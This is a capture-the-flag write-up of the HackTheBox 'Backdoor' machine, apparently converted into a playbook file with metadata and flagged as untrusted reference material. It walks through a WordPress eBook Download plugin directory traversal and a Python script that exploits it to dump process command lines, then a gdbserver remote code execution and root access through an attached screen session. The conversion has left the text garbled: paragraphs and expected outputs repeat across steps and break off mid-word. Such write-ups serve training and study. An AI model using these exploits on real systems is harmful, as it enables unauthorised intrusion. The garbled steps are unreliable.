---
id: challenge-backdoor-4d482e
name: Backdoor
description: Welcome to my another writeup! In this HackTheBox Backdoor machine, you'll learn: Enumerating and exploiting WordPress plugin, gdbserver RCE, privilege escalation via hijacking screen session, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆
category: web
triggers: [backdoor, path_traversal, unknown]
tools: [nmap, gobuster, curl, netcat, python, gdb, file]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-8c53a8299045
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Backdoor

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-8c53a8299045.json` (`TECH-17E5BBE8C037FCA6`)
**Source validation:** `imported`

## When to use

- Backdoor
- path_traversal
- Unknown

## Steps

### 1. Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 3 ports are opened:

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|15:12:20(HKT)] └> export RHOSTS={target_ip} ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|15:12:26(HKT)] └> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt [...] PORT STATE SERVICE REASON VERSION 22/tcp open ssh syn-ack OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0) | ssh-hostkey: | 3072 b4:de:43:38:46:57:db:4c:21:3b:69:f3:db:3c:62:88 (RSA) | ssh-rsa AAAAB3N

### 2. HTTP on port 80

Adding a new host to /etc/hosts: Home page: In the above nmap's script scan, we knew that the web application is using a CMS (Content Management System) called "WordPress": Hence, we can use a tool called wpscan to enumerate plugins and vulnerabilities in this WordPress: Uhh... No plugins?? We can also enumerate WordPress users and bruteforce their password: But no dice... Let's take a step back. Since the machine's name is called "Backdoor", I assume that someone implemented a backdoor in the W

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|15:14:11(HKT)]
└> echo "$RHOSTS backdoor.htb" | sudo tee -a /etc/hosts
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|15:24:05(HKT)] └> wpscan --url http://backdoor.htb/ -e ap [...] [+] Upload directory has listing enabled: http://backdoor.htb/wp-content/uploads/ | Found By: Direct Access (Aggressive Detection) | Confidence: 100% [...] [+] WordPress version 5.8.1 identified (Insecure, released on 2021-09-09). | Found By: Rss Generator (Passive Detection) | - http://backdoor.htb/index.php/feed/, https://wordpress.org/?v=5.8.1 | - http://backdoor.htb/ind

### 3. HTTP on port 80 (command 2)

Adding a new host to /etc/hosts: Home page: In the above nmap's script scan, we knew that the web application is using a CMS (Content Management System) called "WordPress": Hence, we can use a tool called wpscan to enumerate plugins and vulnerabilities in this WordPress: Uhh... No plugins?? We can also enumerate WordPress users and bruteforce their password: But no dice... Let's take a step back. Since the machine's name is called "Backdoor", I assume that someone implemented a backdoor in the W

```bash
|_http-generator: WordPress 5.8.1
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|15:24:05(HKT)] └> wpscan --url http://backdoor.htb/ -e ap [...] [+] Upload directory has listing enabled: http://backdoor.htb/wp-content/uploads/ | Found By: Direct Access (Aggressive Detection) | Confidence: 100% [...] [+] WordPress version 5.8.1 identified (Insecure, released on 2021-09-09). | Found By: Rss Generator (Passive Detection) | - http://backdoor.htb/index.php/feed/, https://wordpress.org/?v=5.8.1 | - http://backdoor.htb/ind

### 4. HTTP on port 80 (command 3)

Adding a new host to /etc/hosts: Home page: In the above nmap's script scan, we knew that the web application is using a CMS (Content Management System) called "WordPress": Hence, we can use a tool called wpscan to enumerate plugins and vulnerabilities in this WordPress: Uhh... No plugins?? We can also enumerate WordPress users and bruteforce their password: But no dice... Let's take a step back. Since the machine's name is called "Backdoor", I assume that someone implemented a backdoor in the W

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|15:47:18(HKT)]
└> searchsploit WordPress ebook download
--------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                       |  Path
--------------------------------------------------------------------- ---------------------------------
WordPress Plugin eBook Download 1.1 - Directory Traversal            | php/webapps/39575.txt
--------------------------------------------------------------------- ---------------------------------
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|15:24:05(HKT)] └> wpscan --url http://backdoor.htb/ -e ap [...] [+] Upload directory has listing enabled: http://backdoor.htb/wp-content/uploads/ | Found By: Direct Access (Aggressive Detection) | Confidence: 100% [...] [+] WordPress version 5.8.1 identified (Insecure, released on 2021-09-09). | Found By: Rss Generator (Passive Detection) | - http://backdoor.htb/index.php/feed/, https://wordpress.org/?v=5.8.1 | - http://backdoor.htb/ind

### 5. Initial Foothold

Then, I wonder what's that 1337 port doing and what it's process ID. In Linux, the /proc directory contains all running processes' information, like file descriptor (stdin, stdout, sterr). Most importantly, we can read the command line of the processes in /proc//cmdline: Hence, we can try to figure out what's that port 1337 process doing. To do so, I'll write a simple Python script to loop through all possible PID (Process ID): As you can see, PID 861 and 874 is weird: When a cronjob is being ra

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|16:18:50(HKT)]
└> cat /proc/*/cmdline
/sbin/initsplash/lib/systemd/systemd-journaldvmware-vmblock-fuse/run/vmblock-fuse-orw,subtype=vmware-vmblock,default_permissions,allow_other,dev,suid/lib/systemd/systemd-udevd/usr/sbin/haveged--Foreground--[...]
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|16:38:12(HKT)] └> python3 enumerate_processes.py [...] [+] Found PID 847: /usr/sbin/CRON-f [+] Found PID 861: /bin/sh-cwhile true;do sleep 1;find /var/run/screen/S-root/ -empty -exec screen -dmS root \;; done [...] [+] Found PID 874: /bin/sh-cwhile true;do su user -c "cd /home/user;gdbserver --once 0.0.0.0:1337 /bin/true;"; done [...] ... ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|16:49:35(HKT)] └> msfvenom -p linux/x64

### 6. Initial Foothold (command 2)

Then, I wonder what's that 1337 port doing and what it's process ID. In Linux, the /proc directory contains all running processes' information, like file descriptor (stdin, stdout, sterr). Most importantly, we can read the command line of the processes in /proc//cmdline: Hence, we can try to figure out what's that port 1337 process doing. To do so, I'll write a simple Python script to loop through all possible PID (Process ID): As you can see, PID 861 and 874 is weird: When a cronjob is being ra

```python
#!/usr/bin/env python3
import requests

if __name__ == '__main__':
    URL = 'http://backdoor.htb/wp-content/plugins/ebook-download/filedownload.php?ebookdownloadurl=../../../../../../../../../..'
    MINIMUM_PID = 1
    MAXIMUM_PID = 10000 # you can change it to whatever you want

    for pid in range(MINIMUM_PID, MAXIMUM_PID):
        exploitURL = f'{URL}/proc/{pid}/cmdline'
        print(f'[*] Trying PID: {pid}', end='\r')
        exploitResponse = requests.get(exploitURL)

        directoryTraversalPath = f'../../../../../../../../../../proc/{pid}/cmdline'
        scriptTag = 'window.close()'
        responseText = ''
        if directoryTraversalPath in exploitResponse.text:
            responseText = exploitResponse.text.replace(directoryTraversalPath, '')
        if scriptTag in exploitResponse.text:
            responseText = responseText.replace(scriptTag, '')

        isEmptyReponseText = True if len(responseText) == 0 else False
        if not isEmptyReponseText:
            print(f'[+] Found PID {pid}: {responseText}')
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|16:38:12(HKT)] └> python3 enumerate_processes.py [...] [+] Found PID 847: /usr/sbin/CRON-f [+] Found PID 861: /bin/sh-cwhile true;do sleep 1;find /var/run/screen/S-root/ -empty -exec screen -dmS root \;; done [...] [+] Found PID 874: /bin/sh-cwhile true;do su user -c "cd /home/user;gdbserver --once 0.0.0.0:1337 /bin/true;"; done [...] ... ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|16:49:35(HKT)] └> msfvenom -p linux/x64

### 7. Initial Foothold (command 3)

Then, I wonder what's that 1337 port doing and what it's process ID. In Linux, the /proc directory contains all running processes' information, like file descriptor (stdin, stdout, sterr). Most importantly, we can read the command line of the processes in /proc//cmdline: Hence, we can try to figure out what's that port 1337 process doing. To do so, I'll write a simple Python script to loop through all possible PID (Process ID): As you can see, PID 861 and 874 is weird: When a cronjob is being ra

```bash
while true;do sleep 1;find /var/run/screen/S-root/ -empty -exec screen -dmS root \;; done
while true;do su user -c "cd /home/user;gdbserver --once 0.0.0.0:1337 /bin/true;"; done
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|16:38:12(HKT)] └> python3 enumerate_processes.py [...] [+] Found PID 847: /usr/sbin/CRON-f [+] Found PID 861: /bin/sh-cwhile true;do sleep 1;find /var/run/screen/S-root/ -empty -exec screen -dmS root \;; done [...] [+] Found PID 874: /bin/sh-cwhile true;do su user -c "cd /home/user;gdbserver --once 0.0.0.0:1337 /bin/true;"; done [...] ... ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Backdoor)-[2023.07.25|16:49:35(HKT)] └> msfvenom -p linux/x64

### 8. user to root

We can now perform basic system enumerations to try to escalate our privilege to root. SUID binary: In here, we can see there's a non-default SUID binary: /usr/bin/screen. Screen or GNU Screen is a terminal multiplexer. In other words, it means that you can start a screen session and then open any number of windows (virtual terminals) inside that session. Processes running in Screen will continue to run when their window is not visible even if you get disconnected. (From https://linuxize.com/pos

```bash
user@Backdoor:/home/user$ find / -perm -4000 2>/dev/null
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/eject/dmcrypt-get-device
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/openssh/ssh-keysign
/usr/bin/passwd
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/at
/usr/bin/su
/usr/bin/sudo
/usr/bin/newgrp
/usr/bin/fusermount
/usr/bin/screen
/usr/bin/umount
/usr/bin/mount
/usr/bin/chsh
/usr/bin/pkexec
```

**Expected:** user@Backdoor:/home/user$ screen [...] [Press Space for next page; Return to end.] $ whoami; id user uid=1000(user) gid=1000(user) groups=1000(user) $ exit [screen is terminating] ... user@Backdoor:/home/user$ screen -x root/17902.root root@Backdoor:~# whoami; id; hostname; ip a whoami; id; hostname; ip a root uid=0(root) gid=0(root) groups=0(root) Backdoor 1: lo: mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000 link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00 inet 127.0.0.1/8 

### 9. user to root (command 2)

We can now perform basic system enumerations to try to escalate our privilege to root. SUID binary: In here, we can see there's a non-default SUID binary: /usr/bin/screen. Screen or GNU Screen is a terminal multiplexer. In other words, it means that you can start a screen session and then open any number of windows (virtual terminals) inside that session. Processes running in Screen will continue to run when their window is not visible even if you get disconnected. (From https://linuxize.com/pos

```bash
user@Backdoor:/home/user$ screen
Please set a terminal type.
```

**Expected:** user@Backdoor:/home/user$ screen [...] [Press Space for next page; Return to end.] $ whoami; id user uid=1000(user) gid=1000(user) groups=1000(user) $ exit [screen is terminating] ... user@Backdoor:/home/user$ screen -x root/17902.root root@Backdoor:~# whoami; id; hostname; ip a whoami; id; hostname; ip a root uid=0(root) gid=0(root) groups=0(root) Backdoor 1: lo: mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000 link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00 inet 127.0.0.1/8 

### 10. user to root (command 3)

We can now perform basic system enumerations to try to escalate our privilege to root. SUID binary: In here, we can see there's a non-default SUID binary: /usr/bin/screen. Screen or GNU Screen is a terminal multiplexer. In other words, it means that you can start a screen session and then open any number of windows (virtual terminals) inside that session. Processes running in Screen will continue to run when their window is not visible even if you get disconnected. (From https://linuxize.com/pos

```bash
user@Backdoor:/home/user$ export TERM=xterm-256color
```

**Expected:** user@Backdoor:/home/user$ screen [...] [Press Space for next page; Return to end.] $ whoami; id user uid=1000(user) gid=1000(user) groups=1000(user) $ exit [screen is terminating] ... user@Backdoor:/home/user$ screen -x root/17902.root root@Backdoor:~# whoami; id; hostname; ip a whoami; id; hostname; ip a root uid=0(root) gid=0(root) groups=0(root) Backdoor 1: lo: mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000 link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00 inet 127.0.0.1/8 

### 11. Rooted

root.txt:

**Expected:** root@Backdoor:~# cat /root/root.txt {Redacted}

## Placeholders to review

`HKT`, `RHOSTS`, `MINIMUM_PID`, `MAXIMUM_PID`, `PID`, `TERM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
